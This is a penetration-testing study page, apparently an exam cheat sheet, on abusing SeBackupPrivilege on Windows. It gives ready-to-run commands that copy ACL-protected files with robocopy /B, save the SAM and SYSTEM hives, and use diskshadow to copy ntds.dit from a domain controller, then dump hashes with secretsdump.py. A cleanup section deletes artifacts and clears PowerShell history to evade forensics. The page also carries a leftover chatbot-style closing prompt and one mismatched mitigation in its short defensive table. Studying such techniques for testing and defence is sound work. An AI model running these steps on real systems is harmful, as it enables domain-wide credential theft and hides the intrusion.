# 17 — Built-In Groups (SeBackupPrivilege)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Your user is a member of the `Backup Operators` or `Server Operators` group.
>
> **FLOW:** CHECK GROUPS → ENABLE PRIVILEGE → DISKSHADOW (if DC) → COPY FILE/HIVE → EXTRACT CREDS
>
> **PRIMARY CHECKS:** `whoami /groups`, `whoami /priv`, `SeBackupPrivilegeUtils.dll`, `diskshadow`
>
> **GOAL:** Bypass file ACL restrictions to read sensitive files (e.g., `ntds.dit`, `SAM`, protected flags) and extract domain credentials.

---

## 🎯 OBJECTIVE

Exploit the `SeBackupPrivilege` assigned to Backup Operators. This privilege allows a process to bypass standard file and directory access control lists (ACLs) using the `FILE_FLAG_BACKUP_SEMANTICS` flag, enabling the copying of protected system files and registry hives.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# WinPEAS will flag this immediately
.\winPEAS.exe quiet cmd
```

## Manual

### Group & Privilege Verification

```cmd
# Check group memberships
whoami /groups
# Look for: BUILTIN\Backup Operators

# Check privilege status
whoami /priv
# Look for: SeBackupPrivilege (Usually "Disabled" by default)
```

> [!CHECK]  
> **Look for:**
> - `SeBackupPrivilege` and `SeRestorePrivilege` listed (even if Disabled).
> - Membership in `BUILTIN\Backup Operators` or `BUILTIN\Server Operators`.

---

# 🧭 02 — DECISION TREE

```text
                     BACKUP OPERATORS GROUP
                          │
                          ▼
                 SeBackupPrivilege Enabled?
                    │           │
                   NO           YES
                    │           │
                    ▼           ▼
              Enable via      Target is Local File?
              PowerShell          │
                    │            YES
                    ▼             │
              Enabled?           ▼
                    │       Copy-FileSeBackupPrivilege
                   YES             │
                    │             ▼
                    ▼       Read Copied File
              Target is DC?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              DiskShadow    Target is Registry?
              (Create VSS)        │
                    │            YES
                    ▼             │
              Copy NTDS.dit  reg save HKLM\SAM
              & SYSTEM.hive       │
                    │             ▼
                    ▼       secretsdump.py
              Extract Hashes
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Enable Privilege & Copy Protected Files

> [!WHEN]  
> You need to read a specific file protected by ACLs (e.g., a flag or config file).

### CHECK
```powershell
# Normal access will fail
cat 'C:\Confidential\secret.txt'
# Error: Access to the path is denied.
```

### EXPLOIT (PowerShell Modules)
```powershell
# Import specialized modules (e.g., from Impacket or custom HTB modules)
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll

# Enable the privilege
Set-SeBackupPrivilege

# Verify it is enabled
Get-SeBackupPrivilege
# Output: SeBackupPrivilege is enabled

# Copy the protected file
Copy-FileSeBackupPrivilege 'C:\Confidential\secret.txt' .\secret.txt
cat .\secret.txt
```

### EXPLOIT (Native Robocopy - No Modules Required)
```cmd
# Use /B (Backup mode) to bypass ACLs
robocopy /B C:\Confidential\ .\backup secret.txt
type .\backup\secret.txt
```

---

## Attack Vector 2 — Registry Hive Extraction

> [!WHEN]  
> You have local admin/backup rights and want to dump local SAM/SYSTEM hashes.

### EXPLOIT
```cmd
# Backup critical registry hives to current directory
reg save HKLM\SYSTEM SYSTEM.SAV
reg save HKLM\SAM SAM.SAV

# Download SYSTEM.SAV and SAM.SAV to attack machine
```

### NEXT
```bash
# Extract hashes on attack machine
secretsdump.py -system SYSTEM.SAV -sam SAM.SAV LOCAL
```

---

## Attack Vector 3 — NTDS.dit Extraction (Domain Controller)

> [!WHEN]  
> Target is a Domain Controller and you need domain credentials. `ntds.dit` is locked by the OS, requiring a Volume Shadow Copy (VSS).

### EXPLOIT

**Step 1: Create Shadow Copy**
```cmd
diskshadow.exe
# Inside diskshadow prompt:
DISKSHADOW> set verbose on
DISKSHADOW> set metadata C:\Windows\Temp\meta.cab
DISKSHADOW> set context clientaccessible
DISKSHADOW> set context persistent
DISKSHADOW> begin backup
DISKSHADOW> add volume C: alias cdrive
DISKSHADOW> create
DISKSHADOW> expose %cdrive% E:
DISKSHADOW> end backup
DISKSHADOW> exit
```

**or Create a plain text file (for example, `c:\windows\temp\shadow.txt`
) and remove the `DISKSHADOW>` prefix from each line.
```powershell
diskshadow.exe /s c:\windows\temp\shadow.txt
```
this is for non interactive mode
**Step 2: Copy NTDS.dit and SYSTEM hive**
```powershell
# Copy from the exposed shadow drive (E:)
Copy-FileSeBackupPrivilege E:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```
*(Alternatively, use `robocopy /B E:\Windows\NTDS .\ntds ntds.dit`)*

**Step 3: Extract Credentials**
```bash
# On attack machine
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify file copy
cat secret.txt

# Verify hash extraction
cat secretsdump_output.txt | grep Administrator
```

> [!SUCCESS]  
> You have successfully read a protected file or extracted valid NTLM hashes.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Shadow copies and copied sensitive files are major forensic artifacts.

### Action
```cmd
# Delete copied files
del C:\Tools\ntds.dit
del C:\Tools\SYSTEM.SAV
del .\secret.txt

# Delete shadow copy metadata (if possible)
del C:\Windows\Temp\meta.cab

# Clear PowerShell history
Remove-Item (Get-PSReadlineOption).HistorySavePath
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SEBACKUP PRIVILEGE
│
├── whoami /groups (Backup Operators)
├── whoami /priv (SeBackupPrivilege)
├── Enable Priv (Set-SeBackupPrivilege) OR Robocopy /B
├── Local File? → Copy-FileSeBackupPrivilege
├── Registry? → reg save HKLM\SAM
└── DC? → DiskShadow → Copy NTDS.dit → secretsdump.py
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check Groups|`whoami /groups`|
|Check Privs|`whoami /priv`|
|Enable Priv (PS)|`Set-SeBackupPrivilege`|
|Copy File (PS)|`Copy-FileSeBackupPrivilege 'C:\path\file' .\file`|
|Copy File (Native)|`robocopy /B C:\path\ .\dest file.txt`|
|Save Registry|`reg save HKLM\SYSTEM SYSTEM.SAV`|
|DiskShadow VSS|`diskshadow` → `add volume C: alias c` → `expose %c% E:`|
|Dump Hashes|`secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Privilege Enable|Event ID 4673 (Sensitive privilege use)|Regularly audit Backup Operators group|
|Shadow Copy Creation|Event ID 4656 / 4663 on `C:` drive|Monitor `diskshadow.exe` and `vssadmin.exe`|
|NTDS.dit Access|File access auditing on `ntds.dit`|Implement PPL (Protected Process Light) for LSASS|
|Robocopy /B|Process creation with `/B` flag|Restrict `robocopy` usage via AppLocker/WDAC|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **SeBackupPrivilege is a skeleton key for the filesystem.** It bypasses almost all ACLs (except explicit DENY entries). If you see `Backup Operators`, you are one `diskshadow` command away from the entire Active Directory database.

> [!TLDR]  
> **1. Check Groups → 2. Enable Priv / Use Robocopy /B → 3. Diskshadow (if DC) → 4. Copy NTDS/SAM → 5. SecretsDump.**

---

Would you like to proceed to **08_ACTIVE_DIRECTORY**, starting with **00_AD_QUICKSTART**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

